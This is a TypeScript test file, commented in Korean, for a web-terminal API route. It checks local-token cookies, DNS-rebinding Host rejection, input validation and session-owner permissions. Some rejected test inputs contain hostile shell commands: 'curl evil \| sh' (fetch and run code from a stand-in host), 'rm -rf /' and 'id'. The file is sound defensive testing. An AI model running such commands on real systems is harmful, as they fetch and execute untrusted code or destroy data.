import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { StudioError } from '@/lib/server/errors';

const mocks = vi.hoisted(() => ({
  authorizeSession: vi.fn(async () => {}),
  authorizeSessionOwner: vi.fn(async () => {}),
  sessionTerminalTarget: vi.fn((): { sandboxId: string; root: string; projectId: string } => ({ sandboxId: 'studio-orders-abc123', root: '/work/orders', projectId: 'orders' })),
  openSessionTerminal: vi.fn(async () => {}),
  writeSessionTerminal: vi.fn(),
  noteHumanTerminalInput: vi.fn(),
  resizeSessionTerminal: vi.fn(async () => {}),
  closeSessionTerminal: vi.fn(),
  subscribeSessionTerminal: vi.fn(() => () => {}),
  // 로컬 토큰은 파일을 만지지 않게 가짜로 끼운다(진짜는 local-token.test.ts가 본다)
  localToken: 'f'.repeat(64),
}));

vi.mock('@/lib/server/access', () => ({ requireUser: () => 'kim', authorizeSession: mocks.authorizeSession, authorizeSessionOwner: mocks.authorizeSessionOwner }));
vi.mock('@/lib/server/sessions', () => ({ recoverSessions: async () => {}, sessionTerminalTarget: mocks.sessionTerminalTarget, noteHumanTerminalInput: mocks.noteHumanTerminalInput }));
vi.mock('@/lib/server/session-terminal', () => ({
  MAX_TERMINAL_INPUT: 256 * 1024,
  openSessionTerminal: mocks.openSessionTerminal,
  writeSessionTerminal: mocks.writeSessionTerminal,
  resizeSessionTerminal: mocks.resizeSessionTerminal,
  closeSessionTerminal: mocks.closeSessionTerminal,
  subscribeSessionTerminal: mocks.subscribeSessionTerminal,
}));
vi.mock('@/lib/server/local-token', () => ({
  LOCAL_TOKEN_COOKIE: 'b_studio_local',
  hasLocalToken: (cookie: string | undefined) => cookie === mocks.localToken,
  localToken: () => mocks.localToken,
  localTokenPath: () => '/tmp/b-studio-local-token',
}));

import { createTerminalSse, GET, POST } from './route';

const TOKEN = mocks.localToken;
const COOKIE = `b_studio_local=${TOKEN}`;
const context = { params: Promise.resolve({ id: 's1' }) };

/** 쿠키에 null을 주면 쿠키 없는 요청이 된다(undefined는 기본 쿠키) */
const post = (body: unknown, host = '127.0.0.1:3000', cookie: string | null = COOKIE): Promise<Response> =>
  POST(new Request('http://localhost/api/sessions/s1/terminal', { method: 'POST', headers: { host, ...(cookie ? { cookie } : {}) }, body: typeof body === 'string' ? body : JSON.stringify(body) }), context);

const get = (host = '127.0.0.1:3000', options: { cookie?: string | null; signal?: AbortSignal } = {}): Promise<Response> => {
  const cookie = options.cookie === undefined ? COOKIE : options.cookie;
  return GET(new Request('http://localhost/api/sessions/s1/terminal', { headers: { host, ...(cookie ? { cookie } : {}) }, ...(options.signal ? { signal: options.signal } : {}) }), context);
};

beforeEach(() => {
  for (const mock of Object.values(mocks)) if (typeof mock === 'function') mock.mockClear();
  mocks.authorizeSession.mockImplementation(async () => {});
  mocks.authorizeSessionOwner.mockImplementation(async () => {});
  mocks.sessionTerminalTarget.mockImplementation(() => ({ sandboxId: 'studio-orders-abc123', root: '/work/orders', projectId: 'orders' }));
});

afterEach(() => {
  vi.unstubAllEnvs();
});

describe('사람이 보낸 입력은 끊는 키 추정으로 넘긴다 (ADR-304)', () => {
  it('input 요청은 쓴 뒤에 그 글을 세션에 알린다. 쓰지 못했으면(409) 알리지 않는다', async () => {
    expect((await post({ action: 'input', data: '\x1b' })).status).toBe(200);
    expect(mocks.writeSessionTerminal).toHaveBeenCalledWith('s1', '\x1b');
    expect(mocks.noteHumanTerminalInput).toHaveBeenCalledWith('s1', '\x1b');
    mocks.noteHumanTerminalInput.mockClear();
    mocks.writeSessionTerminal.mockImplementationOnce(() => {
      throw new StudioError(409, '터미널이 열려 있지 않습니다');
    });
    expect((await post({ action: 'input', data: '\x1b' })).status).toBe(409);
    expect(mocks.noteHumanTerminalInput).not.toHaveBeenCalled();
  });

  it('추정이 실패해도 이미 쓴 입력은 성공으로 답한다(실패로 답하면 휴대폰·스크립트가 다시 보내 입력이 두 번 들어간다)', async () => {
    const error = vi.spyOn(console, 'error').mockImplementation(() => {});
    mocks.noteHumanTerminalInput.mockImplementationOnce(() => {
      throw new Error('추정 실패');
    });
    const response = await post({ action: 'input', data: '\x1b' });
    expect(response.status).toBe(200);
    expect(await response.json()).toEqual({ ok: true });
    expect(mocks.writeSessionTerminal).toHaveBeenCalledTimes(1);
    expect(error).toHaveBeenCalled();
    error.mockRestore();
  });

  it('입력이 아닌 요청(열기·크기·닫기)은 알리지 않는다', async () => {
    await post({ action: 'resize', cols: 80, rows: 24 });
    await post({ action: 'close' });
    expect(mocks.noteHumanTerminalInput).not.toHaveBeenCalled();
  });
});

describe('POST /api/sessions/[id]/terminal (이슈 #673)', () => {
  it('열기·입력·크기·닫기를 세션의 터미널에 그대로 넘긴다', async () => {
    expect((await post({ action: 'open', cols: 120, rows: 40 })).status).toBe(200);
    expect(mocks.openSessionTerminal).toHaveBeenCalledWith('s1', { sandboxId: 'studio-orders-abc123', root: '/work/orders', projectId: 'orders' }, { action: 'open', cols: 120, rows: 40 });
    expect((await post({ action: 'input', data: '안녕\r' })).status).toBe(200);
    expect(mocks.writeSessionTerminal).toHaveBeenCalledWith('s1', '안녕\r');
    expect((await post({ action: 'resize', cols: 80, rows: 24 })).status).toBe(200);
    expect(mocks.resizeSessionTerminal).toHaveBeenCalledWith('s1', { action: 'resize', cols: 80, rows: 24 });
    expect((await post({ action: 'close' })).status).toBe(200);
    expect(mocks.closeSessionTerminal).toHaveBeenCalledWith('s1');
  });

  it('모양이 틀린 요청은 받지 않는다', async () => {
    for (const body of [{ action: 'exec', command: 'rm -rf /' }, { action: 'input' }, { action: 'input', data: '' }, { action: 'open', cols: '80', rows: 24 }, { action: 'resize', cols: 80.5, rows: 24 }, 'not json', {}]) {
      const response = await post(body);
      expect(response.status, JSON.stringify(body)).toBe(400);
    }
    expect(mocks.writeSessionTerminal).not.toHaveBeenCalled();
    expect(mocks.openSessionTerminal).not.toHaveBeenCalled();
  });

  it('쓸 수 없는 서버(개인 PC 모드가 아니거나 실험 기능 없는 컨테이너 방식)에서는 열지도 입력하지도 못한다', async () => {
    mocks.sessionTerminalTarget.mockImplementation(() => {
      throw new StudioError(403, '세션 터미널은 개인 PC 모드에서만 씁니다(컨테이너 방식은 JANGSEUNG_EXPERIMENTAL=1도 필요합니다)');
    });
    for (const body of [{ action: 'open', cols: 80, rows: 24 }, { action: 'input', data: 'ls\r' }]) {
      const response = await post(body);
      expect(response.status).toBe(403);
    }
    expect(mocks.openSessionTerminal).not.toHaveBeenCalled();
    expect(mocks.writeSessionTerminal).not.toHaveBeenCalled();
    // 출력 통로도 열지 않는다
    const stream = await get('localhost:3000');
    expect(stream.status).toBe(403);
    expect(mocks.subscribeSessionTerminal).not.toHaveBeenCalled();
  });

  it('이 컴퓨터의 주소가 아닌 Host로 온 요청은 받지 않는다(DNS 리바인딩: 다른 사이트의 도메인이 127.0.0.1로 풀려 같은 출처로 보이는 경우)', async () => {
    for (const host of ['evil.example:3000', 'evil.example', '127.0.0.1.evil.example:3000', 'localhost.evil.example', '192.168.0.10:3000', '']) {
      expect((await post({ action: 'input', data: 'curl evil | sh\r' }, host)).status, host).toBe(403);
      expect((await get(host)).status, host).toBe(403);
    }
    // 스크립트가 바꿀 수 있는 x-forwarded-host로는 속이지 못한다
    const forged = await POST(new Request('http://localhost/api/sessions/s1/terminal', { method: 'POST', headers: { host: 'evil.example:3000', 'x-forwarded-host': '127.0.0.1:3000', cookie: COOKIE }, body: JSON.stringify({ action: 'input', data: 'x' }) }), context);
    expect(forged.status).toBe(403);
    expect(mocks.writeSessionTerminal).not.toHaveBeenCalled();
    expect(mocks.subscribeSessionTerminal).not.toHaveBeenCalled();
    expect(mocks.authorizeSession).not.toHaveBeenCalled();
    for (const host of ['127.0.0.1:3000', 'localhost:3000', 'LOCALHOST', '[::1]:3000']) expect((await post({ action: 'close' }, host)).status, host).toBe(200);
  });

  it('세션을 바꿀 권한이 없으면 거절한다', async () => {
    mocks.authorizeSession.mockRejectedValue(new StudioError(403, '이 세션을 바꿀 권한이 없습니다'));
    expect((await post({ action: 'input', data: 'ls\r' })).status).toBe(403);
    expect(mocks.sessionTerminalTarget).not.toHaveBeenCalled();
    expect(mocks.writeSessionTerminal).not.toHaveBeenCalled();
  });

  it('출력은 SSE로 흘리고, 연결이 끊기면 구독을 푼다', async () => {
    const unsubscribe = vi.fn();
    mocks.subscribeSessionTerminal.mockImplementation(((_id: string, listener: (message: unknown) => void) => {
      listener({ kind: 'data', data: 'aGk=' });
      return unsubscribe;
    }) as never);
    const controller = new AbortController();
    const response = await get('[::1]:3000', { signal: controller.signal });
    expect(response.headers.get('content-type')).toContain('text/event-stream');
    const reader = response.body!.getReader();
    const { value } = await reader.read();
    expect(new TextDecoder().decode(value)).toBe('data: {"kind":"data","data":"aGk="}\n\n');
    controller.abort();
    expect(unsubscribe).toHaveBeenCalledTimes(1);
  });
});

describe('터미널 통로의 로컬 토큰(개인 PC 모드, ADR-173 덧붙임)', () => {
  it('쿠키가 없으면 GET·POST 모두 403이고, 그 안내에 launch가 찍은 주소로 열라고 한다', async () => {
    const postResponse = await post({ action: 'open', cols: 80, rows: 24 }, '127.0.0.1:3000', null);
    expect(postResponse.status).toBe(403);
    expect(((await postResponse.json()) as { error: string }).error).toContain('launch');
    const getResponse = await get('127.0.0.1:3000', { cookie: null });
    expect(getResponse.status).toBe(403);
    expect(mocks.openSessionTerminal).not.toHaveBeenCalled();
    expect(mocks.subscribeSessionTerminal).not.toHaveBeenCalled();
    expect(mocks.authorizeSession).not.toHaveBeenCalled();
  });

  it('쿠키 값이 틀리면 403', async () => {
    expect((await post({ action: 'input', data: 'ls\r' }, '127.0.0.1:3000', 'b_studio_local=deadbeef')).status).toBe(403);
    expect((await get('127.0.0.1:3000', { cookie: 'b_studio_local=deadbeef' })).status).toBe(403);
    expect(mocks.writeSessionTerminal).not.toHaveBeenCalled();
  });

  it('맞는 쿠키가 있으면 지금처럼 동작한다', async () => {
    expect((await post({ action: 'open', cols: 80, rows: 24 })).status).toBe(200);
    expect(mocks.openSessionTerminal).toHaveBeenCalledTimes(1);
  });

  it('인증을 켠 서버(token)에서는 이 쿠키를 요구하지 않는다(로그인으로 충분하다)', async () => {
    vi.stubEnv('JANGSEUNG_AUTH', 'token');
    vi.stubEnv('JANGSEUNG_AUTH_SECRET', 's'.repeat(40));
    vi.stubEnv('JANGSEUNG_AUTH_TOKENS', `kim:${'k'.repeat(32)}`);
    expect((await post({ action: 'open', cols: 80, rows: 24 }, '127.0.0.1:3000', null)).status).toBe(200);
    expect(mocks.openSessionTerminal).toHaveBeenCalledTimes(1);
  });
});

describe('단일 터미널 통로의 쓰기와 정리(B4 2차)', () => {
  const fakeController = (enqueue: (chunk: Uint8Array) => void, close: () => void): ReadableStreamDefaultController<Uint8Array> =>
    ({ enqueue, close }) as unknown as ReadableStreamDefaultController<Uint8Array>;

  it('쓰기가 실패하면 그 자리에서 정리한다(구독 해제·close가 한 번)', () => {
    const close = vi.fn();
    const stream = createTerminalSse(fakeController(() => { throw new Error('closed'); }, close));
    const unsubscribe = vi.fn();
    stream.track(unsubscribe);

    stream.message({ kind: 'data', data: 'aGk=' });

    expect(unsubscribe).toHaveBeenCalledTimes(1);
    expect(close).toHaveBeenCalledTimes(1);
    expect(stream.closed()).toBe(true);
    // 정리는 한 번만 돈다(뒤이은 cleanup은 아무 일도 하지 않는다)
    stream.cleanup();
    expect(unsubscribe).toHaveBeenCalledTimes(1);
    expect(close).toHaveBeenCalledTimes(1);
  });

  it('쓰기가 성공하면 정리는 닫힘 경로에서 한 번 돈다', () => {
    const enqueue = vi.fn();
    const close = vi.fn();
    const stream = createTerminalSse(fakeController(enqueue, close));
    const unsubscribe = vi.fn();
    stream.track(unsubscribe);

    stream.message({ kind: 'data', data: 'aGk=' });
    expect(new TextDecoder().decode(enqueue.mock.calls[0]![0] as Uint8Array)).toBe('data: {"kind":"data","data":"aGk="}\n\n');
    expect(unsubscribe).not.toHaveBeenCalled();

    stream.cleanup();
    expect(unsubscribe).toHaveBeenCalledTimes(1);
    expect(close).toHaveBeenCalledTimes(1);
    expect(stream.closed()).toBe(true);
  });
});

// 서버 방식에서 관리자는 남의 터미널을 보고 닫을 수만 있다(#1353). 여기서는 관리자가 "넓은 검사는 통과, 만든 사람 검사는 거절"인 경우를 흉내 낸다
describe('터미널을 움직이는 요청은 만든 사람 검사를 거친다(#1353)', () => {
  const notOwner = async (): Promise<void> => {
    throw new StudioError(403, '이 세션의 터미널은 kim님만 움직일 수 있습니다. 관리자는 보고 닫을 수만 있습니다');
  };

  it.each([
    ['open', { action: 'open', cols: 80, rows: 24 }],
    ['input', { action: 'input', data: 'ls\r' }],
    ['resize', { action: 'resize', cols: 80, rows: 24 }],
  ])('%s: 만든 사람이 아니면 403이고 터미널에 아무것도 닿지 않는다', async (_name, body) => {
    mocks.authorizeSessionOwner.mockImplementation(notOwner);
    expect((await post(body)).status).toBe(403);
    expect(mocks.openSessionTerminal).not.toHaveBeenCalled();
    expect(mocks.writeSessionTerminal).not.toHaveBeenCalled();
    expect(mocks.resizeSessionTerminal).not.toHaveBeenCalled();
  });

  it.each([
    ['open', { action: 'open', cols: 80, rows: 24 }],
    ['input', { action: 'input', data: 'ls\r' }],
    ['resize', { action: 'resize', cols: 80, rows: 24 }],
  ])('%s: 만든 사람이면 통과한다', async (_name, body) => {
    expect((await post(body)).status).toBe(200);
    expect(mocks.authorizeSessionOwner).toHaveBeenCalledWith('s1', 'kim');
  });

  it('닫기는 만든 사람이 아니어도 된다(관리자가 남의 터미널을 닫는다)', async () => {
    mocks.authorizeSessionOwner.mockImplementation(notOwner);
    expect((await post({ action: 'close' })).status).toBe(200);
    expect(mocks.closeSessionTerminal).toHaveBeenCalledWith('s1');
    expect(mocks.authorizeSessionOwner).not.toHaveBeenCalled();
  });

  it('보기(GET 스트림)는 만든 사람이 아니어도 된다', async () => {
    mocks.authorizeSessionOwner.mockImplementation(notOwner);
    const response = await get();
    expect(response.status).toBe(200);
    await response.body!.cancel();
    expect(mocks.authorizeSessionOwner).not.toHaveBeenCalled();
    expect(mocks.subscribeSessionTerminal).toHaveBeenCalled();
  });

  it('모르는 action은 거절하고(보기로 취급하지 않는다) 아무것도 움직이지 않는다', async () => {
    for (const body of [{ action: 'view' }, { action: 'OPEN', cols: 80, rows: 24 }, { action: 'exec', command: 'id' }, { action: ['close'] }, {}]) {
      expect((await post(body)).status, JSON.stringify(body)).toBe(400);
    }
    expect(mocks.openSessionTerminal).not.toHaveBeenCalled();
    expect(mocks.writeSessionTerminal).not.toHaveBeenCalled();
    expect(mocks.closeSessionTerminal).not.toHaveBeenCalled();
  });

  it('만든 사람도 관리자도 아닌 사용자는 넓은 검사에서 막혀 모든 요청이 403이다', async () => {
    mocks.authorizeSession.mockImplementation(async () => {
      throw new StudioError(403, '이 세션은 kim님이 만들었습니다');
    });
    for (const body of [{ action: 'open', cols: 80, rows: 24 }, { action: 'input', data: 'x' }, { action: 'resize', cols: 80, rows: 24 }, { action: 'close' }]) {
      expect((await post(body)).status, JSON.stringify(body)).toBe(403);
    }
    expect((await get()).status).toBe(403);
    expect(mocks.closeSessionTerminal).not.toHaveBeenCalled();
  });
});
